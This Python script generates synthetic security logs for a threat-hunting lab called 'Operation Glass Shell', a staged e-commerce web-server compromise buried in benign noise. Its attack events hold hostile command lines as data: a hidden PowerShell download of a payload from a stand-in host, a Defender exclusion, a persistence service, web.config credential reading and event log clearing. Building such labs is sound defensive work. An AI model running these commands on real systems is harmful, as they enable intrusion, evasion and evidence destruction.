#!/usr/bin/env python3
"""Enrich existing MDE/Falcon datasets with full authentic fields and build Lab 3:
   data/web_logs.json (~2,800 Web + Firewall + EDR + Auth events — Operation Glass Shell)
"""

from __future__ import annotations

import datetime as dt
import hashlib
import json
import random
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
DATA_DIR = ROOT / "data"
RNG = random.Random(20261228)


def iso_z(t: dt.datetime) -> str:
    return t.astimezone(dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond // 1000:03d}Z"


def h_sha256(seed: str) -> str:
    return hashlib.sha256(f"lab:{seed}".encode("utf-8")).hexdigest()


def h_sha1(seed: str) -> str:
    return hashlib.sha1(f"lab:{seed}".encode("utf-8")).hexdigest()


def h_md5(seed: str) -> str:
    return hashlib.md5(f"lab:{seed}".encode("utf-8")).hexdigest()


def dev_id(host: str) -> str:
    return hashlib.sha1(f"device:{host}".encode("utf-8")).hexdigest()


def rand_time(base: dt.datetime, span_min: int) -> dt.datetime:
    return base + dt.timedelta(seconds=RNG.randint(0, span_min * 60))


# ---------------------------------------------------------------------------
# 1. Enrich MDE Logs (full authentic Defender XDR / Entra ID field envelope)
# ---------------------------------------------------------------------------
def enrich_mde() -> int:
    path = DATA_DIR / "mde_logs.json"
    rows = json.loads(path.read_text(encoding="utf-8"))
    tenant_id = "00000000-1111-4222-8333-444444444444"
    ip_map = {
        "WS-FIN-011": "10.10.20.41", "WS-FIN-012": "10.10.20.42", "WS-FIN-014": "10.10.20.44",
        "WS-HR-003": "10.10.30.15", "WS-IT-007": "10.10.10.22", "WS-IT-009": "10.10.10.29",
        "WS-DEV-002": "10.10.40.18", "WS-SAL-009": "10.10.50.31", "WS-SAL-012": "10.10.50.42",
        "WS-ENG-005": "10.10.40.29", "WS-ENG-009": "10.10.40.39", "WS-LEG-001": "10.10.60.11",
        "WS-LEG-002": "10.10.60.12", "WS-EXC-001": "10.10.70.10", "SRV-FILE-01": "10.10.100.12",
        "SRV-SQL-01": "10.10.100.25", "SRV-DC-01": "10.10.1.10", "SRV-BKUP-01": "10.10.100.30",
    }
    vendor_map = {
        "chrome.exe": ("Google LLC", "Google Chrome", "Signed"),
        "msedge.exe": ("Microsoft Corporation", "Microsoft Edge", "Signed"),
        "powershell.exe": ("Microsoft Corporation", "Windows PowerShell", "Signed"),
        "schtasks.exe": ("Microsoft Corporation", "Windows Task Scheduler", "Signed"),
        "whoami.exe": ("Microsoft Corporation", "Microsoft Windows", "Signed"),
        "nltest.exe": ("Microsoft Corporation", "Microsoft Windows", "Signed"),
        "net.exe": ("Microsoft Corporation", "Microsoft Windows", "Signed"),
        "dsquery.exe": ("Microsoft Corporation", "Microsoft Windows", "Signed"),
        "7z.exe": ("Igor Pavlov", "7-Zip Console", "Signed"),
        "rclone.exe": ("Nick Craig-Wood", "rclone", "Unsigned"),
    }

    for idx, ev in enumerate(rows, start=1):
        tbl = ev.get("Table", "")
        host = ev.get("DeviceName", "")
        user = ev.get("AccountName") or ev.get("RequestAccountName") or ""
        ev["ReportId"] = 100000 + idx
        if host:
            ev["DeviceId"] = dev_id(host)
            ev["OSPlatform"] = "WindowsServer2022" if host.startswith("SRV-") else "Windows11"
            ev["DeviceCategory"] = "Server" if host.startswith("SRV-") else "Workstation"
        if tbl == "DeviceProcessEvents":
            fn = ev.get("FileName", "").lower()
            comp, prod, sig = vendor_map.get(fn, ("Microsoft Corporation", "Microsoft Windows Operating System", "Signed"))
            ev["AccountDomain"] = "CORP"
            ev["AccountUpn"] = f"{user}@corp.example.invalid" if user else ""
            ev["AccountSid"] = f"S-1-5-21-381920411-1029384756-918273645-{1100 + (abs(hash(user)) % 400)}"
            ev["MD5"] = h_md5(f"proc-{fn}-{idx}")
            ev["SHA1"] = h_sha1(f"proc-{fn}-{idx}")
            ev["InitiatingProcessId"] = 2000 + (idx % 3000)
            ev["InitiatingProcessAccountName"] = user
            ev["InitiatingProcessAccountDomain"] = "CORP"
            ev["InitiatingProcessFolderPath"] = r"C:\Windows\explorer.exe" if ev.get("InitiatingProcessFileName") == "explorer.exe" else r"C:\Windows\System32"
            ev["InitiatingProcessCommandLine"] = ev.get("InitiatingProcessFileName", "")
            ev["InitiatingProcessSHA256"] = h_sha256(f"parent-{ev.get('InitiatingProcessFileName', '')}")
            ev["ProcessVersionInfoCompanyName"] = comp
            ev["ProcessVersionInfoProductName"] = prod
            ev["SignatureStatus"] = sig
            ev["IsElevated"] = ev.get("ProcessIntegrityLevel") in ("High", "System")
        elif tbl == "DeviceNetworkEvents":
            ev["LocalIP"] = ip_map.get(host, "10.10.20.99")
            ev["LocalPort"] = RNG.randint(49152, 65000)
            ev["Protocol"] = "Tcp"
            ev["InitiatingProcessId"] = 7742 if ev.get("InitiatingProcessFileName") == "powershell.exe" else RNG.randint(1500, 9000)
            ev["InitiatingProcessSHA256"] = h_sha256(ev.get("InitiatingProcessFileName", ""))
            ev["SentBytes"] = 48210000 if ev.get("InitiatingProcessFileName") == "rclone.exe" else RNG.randint(600, 14000)
            ev["ReceivedBytes"] = 215400 if ev.get("RemoteIP") == "203.0.113.77" else RNG.randint(1200, 38000)
        elif tbl == "DeviceFileEvents":
            ev["FileSize"] = 18432 if ev.get("FileName") == "inv_helper.ps1" else RNG.randint(2048, 950000)
            ev["MD5"] = h_md5(ev.get("FileName", ""))
            ev["SHA1"] = h_sha1(ev.get("FileName", ""))
            ev["FileOriginUrl"] = "https://verify-docs.example.invalid/stage/check.ps1" if ev.get("FileName") == "inv_helper.ps1" else ""
            ev["MarkOfTheWebZoneId"] = 3 if ev.get("FileName") == "inv_helper.ps1" else 0
            ev["InitiatingProcessSHA256"] = h_sha256(ev.get("InitiatingProcessFileName", ""))
        elif tbl == "DeviceRegistryEvents":
            ev["RegistryValueType"] = "REG_SZ"
            ev["PreviousRegistryValueData"] = ""
            ev["InitiatingProcessSHA256"] = h_sha256(ev.get("InitiatingProcessFileName", ""))
        elif tbl == "SigninLogs":
            is_bad = ev.get("Country") == "DE"
            is_ae = ev.get("Country") == "AE"
            ev["TenantId"] = tenant_id
            ev["CorrelationId"] = f"corr-{idx:06d}"
            ev["SessionId"] = f"sess-{idx:06d}"
            ev["AuthenticationRequirement"] = "multiFactorAuthentication"
            ev["ConditionalAccessStatus"] = "failure" if ev.get("ResultType") == "500121" else "success"
            ev["RiskLevelDuringSignIn"] = "high" if is_bad else "none"
            ev["DeviceOS"] = "Linux" if is_bad else "Windows11"
            ev["IsManagedDevice"] = False if is_bad else True
            ev["IsCompliantDevice"] = False if is_bad else True
            ev["City"] = "Frankfurt" if is_bad else ("Dubai" if is_ae else "Cairo")
            ev["ASN"] = 64500 if is_bad else (64512 if is_ae else 8452)
        elif tbl == "AuditLogs":
            ev["TenantId"] = tenant_id
            ev["CorrelationId"] = f"aud-{idx:06d}"
            ev["Category"] = "ApplicationManagement" if "Consent" in ev.get("OperationName", "") else "UserManagement"
            ev["InitiatedByType"] = "user"
        elif tbl == "CloudAppEvents":
            ev["TenantId"] = tenant_id
            ev["Workload"] = "Exchange" if "Exchange" in ev.get("Application", "") else "SharePoint"
            ev["UserAgent"] = "Mozilla/5.0 (X11; Linux x86_64) Firefox/131.0" if ev.get("CountryCode") == "DE" else "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/132.0"
            ev["SessionId"] = f"cloud-{idx:06d}"

    path.write_text(json.dumps(rows, ensure_ascii=False), encoding="utf-8")
    return len(rows)


# ---------------------------------------------------------------------------
# 2. Enrich CrowdStrike Falcon Logs (full authentic sensor envelope)
# ---------------------------------------------------------------------------
def enrich_falcon() -> int:
    path = DATA_DIR / "falcon_logs.json"
    rows = json.loads(path.read_text(encoding="utf-8"))
    cid = "abcdef0123456789abcdef0123456789"
    ip_map = {
        "WS-OPS-01": "10.20.50.11", "WS-OPS-02": "10.20.50.12", "WS-FIN-09": "10.20.60.19",
        "WS-IT-03": "10.20.40.13", "SRV-WEB-02": "10.20.10.22", "SRV-APP-04": "10.20.10.44",
        "SRV-DC-01": "10.20.1.10", "SRV-SQL-02": "10.20.10.60", "WS-HR-04": "10.20.70.14",
        "WS-DEV-06": "10.20.80.16", "WS-DEV-07": "10.20.80.17", "WS-SAL-05": "10.20.90.15",
        "WS-SEC-01": "10.20.40.25", "JMP-IT-01": "10.20.1.50", "SRV-BKUP-01": "10.20.10.90",
        "SRV-FILE-02": "10.20.10.33",
    }

    for idx, ev in enumerate(rows, start=1):
        host = ev.get("ComputerName", "UNKNOWN")
        ev["cid"] = cid
        ev["aid"] = hashlib.md5(f"aid:{host}".encode("utf-8")).hexdigest()
        ev["event_platform"] = "Win"
        ev["aip"] = ip_map.get(host, "10.20.0.1")
        ev["LocalAddressIP4"] = ip_map.get(host, "10.20.0.1")
        ev["id"] = f"evt-{idx:07d}"
        ename = ev.get("event_simpleName", "")
        if ename == "ProcessRollup2":
            ev["RawProcessId"] = 1000 + (idx % 12000)
            ev["ParentProcessId"] = 400 + (idx % 5000)
            ev["TargetProcessId"] = 100000 + idx
            ev["GrandParentBaseFileName"] = "services.exe" if ev.get("ParentBaseFileName") in ("w3wp.exe", "svchost.exe") else "userinit.exe"
            ev["IntegrityLevel"] = "16384" if ev.get("UserName") in ("SYSTEM", "svc_app") else "8192"
            ev["MD5HashData"] = h_md5(ev.get("ImageFileName", "") + str(idx % 20))
            ev["SHA1HashData"] = h_sha1(ev.get("ImageFileName", "") + str(idx % 20))
            ev["SessionId"] = "0" if host.startswith("SRV-") else "1"
        elif ename == "NetworkConnectIP4":
            ev["LocalPort"] = RNG.randint(49152, 65000)
            ev["Protocol"] = "6"
            ev["ConnectionDirection"] = "0"
            ev["ContextImageFileName"] = rf"\Device\HarddiskVolume3\Windows\Temp\{ev.get('ContextBaseFileName')}" if ev.get("ContextBaseFileName") == "svc_check.exe" else rf"\Device\HarddiskVolume3\Windows\System32\{ev.get('ContextBaseFileName', 'svchost.exe')}"
            ev["SentBytes"] = 4200 if ev.get("RemotePort") == 8443 else RNG.randint(400, 12000)
            ev["ReceivedBytes"] = 1800 if ev.get("RemotePort") == 8443 else RNG.randint(800, 28000)
        elif ename == "DnsRequest":
            ev["QueryStatus"] = "0"
            ev["RequestType"] = "1"
            ev["IP4Records"] = "203.0.113.55;" if "vault-cdn" in ev.get("DomainName", "") else "198.51.100.30;"
        elif ename == "FileWritten":
            ev["Size"] = 148480 if "svc_check" in ev.get("TargetFileName", "") else RNG.randint(4096, 800000)
            ev["MD5HashData"] = h_md5(ev.get("TargetFileName", ""))
            ev["SHA1HashData"] = h_sha1(ev.get("TargetFileName", ""))
            ev["IsOnRemovableDisk"] = "0"
        elif ename in ("UserLogon", "UserLogonFailed"):
            ev["LogonType"] = "3"
            ev["AuthenticationPackage"] = "NTLM" if ev.get("RemoteAddressIP4") == "192.0.2.88" else "Kerberos"
            ev["LogonServer"] = "SRV-DC-01"
            ev["Status"] = "0x0" if ename == "UserLogon" else "0xc000006d"
            ev["FailureReason"] = "" if ename == "UserLogon" else "Bad password"

    path.write_text(json.dumps(rows, ensure_ascii=False), encoding="utf-8")
    return len(rows)


# ---------------------------------------------------------------------------
# 3. Build Lab 3: HARD Web Server Compromise ("Operation Glass Shell")
# ---------------------------------------------------------------------------
def build_web_lab() -> tuple[list[dict], dict]:
    base = dt.datetime(2026, 12, 27, 13, 0, 0, tzinfo=dt.timezone.utc)
    events: list[dict] = []

    web_host = "SRV-ECOM-WEB01"
    web_ip = "10.30.10.15"
    db_host = "SRV-ECOM-DB01"
    db_ip = "10.30.10.50"
    attacker_ip = "203.0.113.210"
    exfil_ip = "203.0.113.215"
    exfil_domain = "backup-cdn.example.invalid"
    scanner_ip = "198.51.100.144"  # noisy decoy scanner (all 404/403)
    monitor_ip = "10.30.1.99"      # benign internal uptime monitor
    payload_sha = h_sha256("app_health.exe")
    shell_sha = h_sha256("diag_cache.aspx")

    benign_uris = [
        ("GET", "/", 200),
        ("GET", "/products", 200),
        ("GET", "/products?cat=electronics", 200),
        ("GET", "/products?cat=books", 200),
        ("GET", "/cart", 200),
        ("POST", "/api/v1/checkout", 200),
        ("GET", "/static/app.bundle.js", 200),
        ("GET", "/static/styles.css", 304),
        ("GET", "/login", 200),
        ("POST", "/api/v1/auth", 200),
        ("GET", "/about", 200),
        ("GET", "/favicon.ico", 404),
        ("GET", "/old-promo", 301),
    ]
    benign_uas = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/132.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) Safari/605.1.15",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) Mobile/15E148",
        "Mozilla/5.0 (X11; Linux x86_64) Firefox/131.0",
        "Googlebot/2.1 (+http://www.google.com/bot.html)",
    ]
    client_ips = [f"198.51.100.{i}" for i in range(10, 90)]

    # --- Heavy Web Server Traffic Noise (~1,350 requests) ---
    for i in range(1200):
        method, uri, status = RNG.choice(benign_uris)
        cip = RNG.choice(client_ips)
        events.append({
            "Table": "WebServerLogs",
            "Timestamp": iso_z(rand_time(base, 360)),
            "DeviceName": web_host,
            "ServerIP": web_ip,
            "ClientIP": cip,
            "Method": method,
            "UriPath": uri.split("?")[0],
            "UriQuery": uri.split("?")[1] if "?" in uri else "",
            "StatusCode": status,
            "UserAgent": RNG.choice(benign_uas),
            "ContentType": "application/json" if "/api/" in uri else "text/html",
            "RequestBytes": RNG.randint(250, 2400),
            "ResponseBytes": RNG.randint(400, 98000),
            "TimeTakenMs": RNG.randint(8, 320),
            "Username": "-",
        })

    # Benign internal uptime monitor (60 healthchecks)
    for k in range(60):
        events.append({
            "Table": "WebServerLogs",
            "Timestamp": iso_z(base + dt.timedelta(minutes=k * 5)),
            "DeviceName": web_host,
            "ServerIP": web_ip,
            "ClientIP": monitor_ip,
            "Method": "GET",
            "UriPath": "/health",
            "UriQuery": "",
            "StatusCode": 200,
            "UserAgent": "UptimeRobot-Internal/1.2",
            "ContentType": "application/json",
            "RequestBytes": 120,
            "ResponseBytes": 64,
            "TimeTakenMs": 5,
            "Username": "svc_monitor",
        })

    # Noisy decoy vulnerability scanner (ALL 403/404 — red herring!)
    scan_paths = ["/wp-admin/", "/phpmyadmin/", "/.env", "/.git/config", "/backup.sql", "/admin.php", "/actuator/env", "/server-status"]
    for k in range(110):
        sp = RNG.choice(scan_paths)
        events.append({
            "Table": "WebServerLogs",
            "Timestamp": iso_z(dt.datetime(2026, 12, 27, 13, 40, 0, tzinfo=dt.timezone.utc) + dt.timedelta(seconds=k * 4)),
            "DeviceName": web_host,
            "ServerIP": web_ip,
            "ClientIP": scanner_ip,
            "Method": "GET",
            "UriPath": sp,
            "UriQuery": "",
            "StatusCode": RNG.choice([403, 404]),
            "UserAgent": "Nikto/2.5.0",
            "ContentType": "text/html",
            "RequestBytes": 210,
            "ResponseBytes": 310,
            "TimeTakenMs": 14,
            "Username": "-",
        })

    # --- Background Firewall Noise (~600 events) ---
    for i in range(600):
        src = RNG.choice([web_ip, db_ip, "10.30.10.20", "10.30.10.25", "10.30.20.12"])
        dst, dport, dname = RNG.choice([
            (db_ip, 1433, db_host),
            ("198.51.100.5", 443, "payment-api.example.invalid"),
            ("198.51.100.6", 443, "shipping-api.example.invalid"),
            ("198.51.100.7", 53, "dns.example.invalid"),
            ("10.30.1.10", 389, "SRV-DC-01"),
        ])
        events.append({
            "Table": "FirewallLogs",
            "Timestamp": iso_z(rand_time(base, 360)),
            "DeviceName": "FW-DMZ-01",
            "Action": "allow",
            "SourceIP": src,
            "DestinationIP": dst,
            "DestinationPort": dport,
            "Protocol": "UDP" if dport == 53 else "TCP",
            "DestinationHost": dname,
            "SentBytes": RNG.randint(400, 35000),
            "ReceivedBytes": RNG.randint(600, 95000),
            "PolicyName": "DMZ-Standard-Egress" if not dst.startswith("10.") else "DMZ-to-Internal-App",
        })

    # --- Background EDR Process / Network / File Noise (~600 events) ---
    for i in range(400):
        h = RNG.choice([web_host, db_host, "SRV-ECOM-APP02"])
        p, c, cmd = RNG.choice([
            ("services.exe", "w3wp.exe", r"c:\windows\system32\inetsrv\w3wp.exe -ap EcomPortal"),
            ("services.exe", "svchost.exe", "svchost.exe -k netsvcs"),
            ("services.exe", "MsMpEng.exe", "MsMpEng.exe"),
            ("services.exe", "sqlservr.exe", r"C:\Program Files\Microsoft SQL Server\sqlservr.exe -s MSSQLSERVER"),
            ("svchost.exe", "taskhostw.exe", "taskhostw.exe"),
            ("w3wp.exe", "csc.exe", r"C:\Windows\Microsoft.NET\Framework64\csc.exe /noconfig"),
        ])
        events.append({
            "Table": "DeviceProcessEvents",
            "Timestamp": iso_z(rand_time(base, 360)),
            "DeviceName": h,
            "DeviceId": dev_id(h),
            "AccountName": "IIS APPPOOL\\EcomPortal" if c == "w3wp.exe" else "SYSTEM",
            "InitiatingProcessFileName": p,
            "FileName": c,
            "FolderPath": r"C:\Windows\System32",
            "ProcessCommandLine": cmd,
            "ProcessIntegrityLevel": "System" if c in ("svchost.exe", "MsMpEng.exe") else "Medium",
            "SHA256": h_sha256(f"web-benign-{c}-{i%10}"),
            "MD5": h_md5(f"web-benign-{c}-{i%10}"),
        })

    for i in range(150):
        events.append({
            "Table": "DeviceFileEvents",
            "Timestamp": iso_z(rand_time(base, 360)),
            "DeviceName": web_host,
            "RequestAccountName": "IIS APPPOOL\\EcomPortal",
            "ActionType": "FileCreated",
            "InitiatingProcessFileName": "w3wp.exe",
            "FileName": f"product_img_{i}.jpg",
            "FolderPath": r"C:\inetpub\wwwroot\uploads",
            "FileSize": RNG.randint(15000, 350000),
            "ContentType": "image/jpeg",
            "SHA256": h_sha256(f"prod-img-{i}"),
        })

    for i in range(80):
        events.append({
            "Table": "AuthLogs",
            "Timestamp": iso_z(rand_time(base, 360)),
            "DeviceName": RNG.choice([web_host, db_host]),
            "AccountName": RNG.choice(["it.admin", "svc_ecom_db", "svc_backup"]),
            "SourceIP": RNG.choice(["10.30.1.50", web_ip]),
            "LogonType": "Network" if i % 3 else "RDP",
            "Result": "Success" if i % 10 != 0 else "Failed",
            "AuthPackage": "Kerberos",
        })

    # =======================================================================
    # COMPLETE HARD ATTACK STORY: "Operation Glass Shell"
    # =======================================================================
    attack = [
        # 1. Attacker recon (14:02Z)
        {
            "Table": "WebServerLogs",
            "Timestamp": "2026-12-27T14:02:10.000Z",
            "DeviceName": web_host,
            "ServerIP": web_ip,
            "ClientIP": attacker_ip,
            "Method": "GET",
            "UriPath": "/api/v1/upload",
            "UriQuery": "",
            "StatusCode": 405,
            "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0",
            "ContentType": "application/json",
            "RequestBytes": 280,
            "ResponseBytes": 145,
            "TimeTakenMs": 12,
            "Username": "-",
        },
        # 2. Malicious Webshell Upload via /api/v1/upload (Content-Type spoofing!)
        {
            "Table": "WebServerLogs",
            "Timestamp": "2026-12-27T14:03:45.000Z",
            "DeviceName": web_host,
            "ServerIP": web_ip,
            "ClientIP": attacker_ip,
            "Method": "POST",
            "UriPath": "/api/v1/upload",
            "UriQuery": "name=diag_cache.aspx",
            "StatusCode": 201,
            "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0",
            "ContentType": "image/jpeg",
            "RequestBytes": 9412,
            "ResponseBytes": 212,
            "TimeTakenMs": 68,
            "Username": "-",
        },
        {
            "Table": "DeviceFileEvents",
            "Timestamp": "2026-12-27T14:03:45.400Z",
            "DeviceName": web_host,
            "RequestAccountName": "IIS APPPOOL\\EcomPortal",
            "ActionType": "FileCreated",
            "InitiatingProcessFileName": "w3wp.exe",
            "FileName": "diag_cache.aspx",
            "FolderPath": r"C:\inetpub\wwwroot\uploads",
            "FileSize": 8910,
            "ContentType": "image/jpeg",
            "SHA256": shell_sha,
        },
        # 3. Webshell Command Execution hits
        {
            "Table": "WebServerLogs",
            "Timestamp": "2026-12-27T14:04:12.000Z",
            "DeviceName": web_host,
            "ServerIP": web_ip,
            "ClientIP": attacker_ip,
            "Method": "GET",
            "UriPath": "/uploads/diag_cache.aspx",
            "UriQuery": "key=sysinfo&c=whoami",
            "StatusCode": 200,
            "UserAgent": "curl/8.6.0",
            "ContentType": "text/plain",
            "RequestBytes": 190,
            "ResponseBytes": 420,
            "TimeTakenMs": 41,
            "Username": "-",
        },
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T14:04:12.250Z",
            "DeviceName": web_host,
            "DeviceId": dev_id(web_host),
            "AccountName": "IIS APPPOOL\\EcomPortal",
            "InitiatingProcessFileName": "w3wp.exe",
            "FileName": "cmd.exe",
            "FolderPath": r"C:\Windows\System32",
            "ProcessCommandLine": r"cmd.exe /c whoami & type C:\inetpub\wwwroot\web.config",
            "ProcessIntegrityLevel": "Medium",
            "SHA256": h_sha256("cmd.exe"),
            "MD5": h_md5("cmd.exe"),
        },
        # 4. Payload Drop via PowerShell
        {
            "Table": "WebServerLogs",
            "Timestamp": "2026-12-27T14:05:30.000Z",
            "DeviceName": web_host,
            "ServerIP": web_ip,
            "ClientIP": attacker_ip,
            "Method": "POST",
            "UriPath": "/uploads/diag_cache.aspx",
            "UriQuery": "key=fetch",
            "StatusCode": 200,
            "UserAgent": "curl/8.6.0",
            "ContentType": "application/x-www-form-urlencoded",
            "RequestBytes": 640,
            "ResponseBytes": 120,
            "TimeTakenMs": 890,
            "Username": "-",
        },
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T14:05:30.300Z",
            "DeviceName": web_host,
            "DeviceId": dev_id(web_host),
            "AccountName": "IIS APPPOOL\\EcomPortal",
            "InitiatingProcessFileName": "w3wp.exe",
            "FileName": "powershell.exe",
            "FolderPath": r"C:\Windows\System32\WindowsPowerShell\v1.0",
            "ProcessCommandLine": r'powershell.exe -w hidden -Command "Invoke-WebRequest https://backup-cdn.example.invalid/bin/app_health.exe -OutFile C:\ProgramData\Cache\app_health.exe"',
            "ProcessIntegrityLevel": "Medium",
            "SHA256": h_sha256("powershell.exe"),
            "MD5": h_md5("powershell.exe"),
        },
        {
            "Table": "DeviceFileEvents",
            "Timestamp": "2026-12-27T14:05:31.500Z",
            "DeviceName": web_host,
            "RequestAccountName": "IIS APPPOOL\\EcomPortal",
            "ActionType": "FileCreated",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "app_health.exe",
            "FolderPath": r"C:\ProgramData\Cache",
            "FileSize": 264192,
            "ContentType": "application/octet-stream",
            "SHA256": payload_sha,
        },
        # 5. Defense Evasion: Defender Exclusion + Log Clearing
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T14:06:15.000Z",
            "DeviceName": web_host,
            "DeviceId": dev_id(web_host),
            "AccountName": "svc_ecom_db",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "powershell.exe",
            "FolderPath": r"C:\Windows\System32\WindowsPowerShell\v1.0",
            "ProcessCommandLine": r"powershell.exe -Command Add-MpPreference -ExclusionPath C:\ProgramData\Cache",
            "ProcessIntegrityLevel": "High",
            "SHA256": h_sha256("powershell.exe"),
            "MD5": h_md5("powershell.exe"),
        },
        # 6. Persistence: Malicious Service EcomTelemetrySvc
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T14:07:02.000Z",
            "DeviceName": web_host,
            "DeviceId": dev_id(web_host),
            "AccountName": "svc_ecom_db",
            "InitiatingProcessFileName": "cmd.exe",
            "FileName": "sc.exe",
            "FolderPath": r"C:\Windows\System32",
            "ProcessCommandLine": r'sc.exe create EcomTelemetrySvc binPath= "C:\ProgramData\Cache\app_health.exe" start= auto',
            "ProcessIntegrityLevel": "High",
            "SHA256": h_sha256("sc.exe"),
            "MD5": h_md5("sc.exe"),
        },
        # 7. Lateral / DB Auth using stolen web.config creds
        {
            "Table": "AuthLogs",
            "Timestamp": "2026-12-27T14:08:20.000Z",
            "DeviceName": db_host,
            "AccountName": "svc_ecom_db",
            "SourceIP": web_ip,
            "LogonType": "Network",
            "Result": "Success",
            "AuthPackage": "NTLM",
        },
        # 8. DB Query Bulk Pull (Firewall shows massive internal ReceivedBytes on 1433)
        {
            "Table": "FirewallLogs",
            "Timestamp": "2026-12-27T14:09:44.000Z",
            "DeviceName": "FW-DMZ-01",
            "Action": "allow",
            "SourceIP": web_ip,
            "DestinationIP": db_ip,
            "DestinationPort": 1433,
            "Protocol": "TCP",
            "DestinationHost": db_host,
            "SentBytes": 18200,
            "ReceivedBytes": 612400000,
            "PolicyName": "DMZ-to-Internal-App",
        },
        # 9. Data Staging via 7z
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T14:11:10.000Z",
            "DeviceName": web_host,
            "DeviceId": dev_id(web_host),
            "AccountName": "svc_ecom_db",
            "InitiatingProcessFileName": "app_health.exe",
            "FileName": "7z.exe",
            "FolderPath": r"C:\Program Files\7-Zip",
            "ProcessCommandLine": r"7z.exe a C:\ProgramData\Cache\orders_dump.7z C:\ProgramData\Cache\export.csv",
            "ProcessIntegrityLevel": "High",
            "SHA256": h_sha256("7z.exe"),
            "MD5": h_md5("7z.exe"),
        },
        # 10. Large Exfiltration over non-standard port 8443 (~418 MB)
        {
            "Table": "FirewallLogs",
            "Timestamp": "2026-12-27T14:13:05.000Z",
            "DeviceName": "FW-DMZ-01",
            "Action": "allow",
            "SourceIP": web_ip,
            "DestinationIP": exfil_ip,
            "DestinationPort": 8443,
            "Protocol": "TCP",
            "DestinationHost": exfil_domain,
            "SentBytes": 438304768,
            "ReceivedBytes": 14800,
            "PolicyName": "DMZ-Standard-Egress",
        },
        # 11. Defense Evasion: Clearing Application Log
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T14:15:22.000Z",
            "DeviceName": web_host,
            "DeviceId": dev_id(web_host),
            "AccountName": "svc_ecom_db",
            "InitiatingProcessFileName": "cmd.exe",
            "FileName": "wevtutil.exe",
            "FolderPath": r"C:\Windows\System32",
            "ProcessCommandLine": "wevtutil.exe cl Application",
            "ProcessIntegrityLevel": "High",
            "SHA256": h_sha256("wevtutil.exe"),
            "MD5": h_md5("wevtutil.exe"),
        },
    ]

    # Extra webshell hits for realistic timeline
    for k in range(5):
        attack.append({
            "Table": "WebServerLogs",
            "Timestamp": iso_z(dt.datetime(2026, 12, 27, 14, 10, k * 11, tzinfo=dt.timezone.utc)),
            "DeviceName": web_host,
            "ServerIP": web_ip,
            "ClientIP": attacker_ip,
            "Method": "GET",
            "UriPath": "/uploads/diag_cache.aspx",
            "UriQuery": f"key=exec&step={k+1}",
            "StatusCode": 200,
            "UserAgent": "curl/8.6.0",
            "ContentType": "text/plain",
            "RequestBytes": 210,
            "ResponseBytes": 1840,
            "TimeTakenMs": 55,
            "Username": "-",
        })

    events.extend(attack)
    events.sort(key=lambda e: e["Timestamp"])
    (DATA_DIR / "web_logs.json").write_text(json.dumps(events, ensure_ascii=False), encoding="utf-8")
    return events, {"payload_sha": payload_sha, "shell_sha": shell_sha, "attacker_ip": attacker_ip, "exfil_ip": exfil_ip}


def main() -> None:
    mde_n = enrich_mde()
    fal_n = enrich_falcon()
    web_events, web_meta = build_web_lab()
    print(f"Enriched MDE:    {mde_n} events")
    print(f"Enriched Falcon: {fal_n} events")
    print(f"Built Web Lab:   {len(web_events)} events (meta={web_meta})")
    print(f"TOTAL RAW LOGS:  {mde_n + fal_n + len(web_events)} events")


if __name__ == "__main__":
    main()
